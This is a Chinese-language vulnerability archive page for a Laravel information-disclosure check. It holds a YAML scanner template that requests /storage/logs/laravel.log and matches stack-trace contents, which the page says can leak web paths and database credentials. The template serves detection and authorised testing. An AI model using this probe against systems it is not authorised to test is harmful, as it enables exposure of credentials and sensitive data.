---
title: 'laravel-improper-webdir: Laravel Improper Webdir'
cve: ''
severity: 高危
type: ''
vendor: laravel
product: laravel-improper-webdir
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/laravel-improper-webdir.yaml
biupoc_url: https://poc.biu.life/ti/N8Fidylr1tOoksciDcxUMfTHqal_CQdEKuOU_hC9x8OZwGI3E0gD5xysSxlaQH3Xp9CYxGTuOT90TY4
references:
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/laravel-improper-webdir.yml
- https://github.com/IMULMUL/xray-1/pull/88
- https://github.com/shadow1ng/fscan/issues/122
- https://www.ddosi.org/afrog/
- https://buaq.net/go-158839.html
- https://mygit.osfipin.com/release/35715828
---

# laravel-improper-webdir: Laravel Improper Webdir

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N8Fidylr1tOoksciDcxUMfTHqal_CQdEKuOU_hC9x8OZwGI3E0gD5xysSxlaQH3Xp9CYxGTuOT90TY4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：laravel-improper-webdir
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Laravel 开启 Debug mode，可能泄露web路径、数据库账号密码等敏感信息

## PoC

```yaml
id: laravel-improper-webdir

info:
  name: Laravel Improper Webdir
  author: Dem0ns
  severity: high
  description: |-
    Laravel 开启 Debug mode，可能泄露web路径、数据库账号密码等敏感信息
  tags: laravel,disclosure
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /storage/logs/laravel.log
    expression: response.status == 200 && (response.content_type.contains("plain") || response.content_type.contains("octet-stream")) && (response.body.bcontains(b"vendor\\laravel\\framework") || response.body.bcontains(b"vendor/laravel/framework")) && (response.body.bcontains(b"stacktrace") || response.body.bcontains(b"Stack trace"))
expression: r0()
```

独立文件：[`pocs/2025/2025_laravel-improper-webdir-laravel-improper-webdir.yaml`](../../pocs/2025/2025_laravel-improper-webdir-laravel-improper-webdir.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/laravel-improper-webdir.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/laravel-improper-webdir.yml
- https://github.com/IMULMUL/xray-1/pull/88
- https://github.com/shadow1ng/fscan/issues/122
- https://www.ddosi.org/afrog/
- https://buaq.net/go-158839.html
- https://mygit.osfipin.com/release/35715828
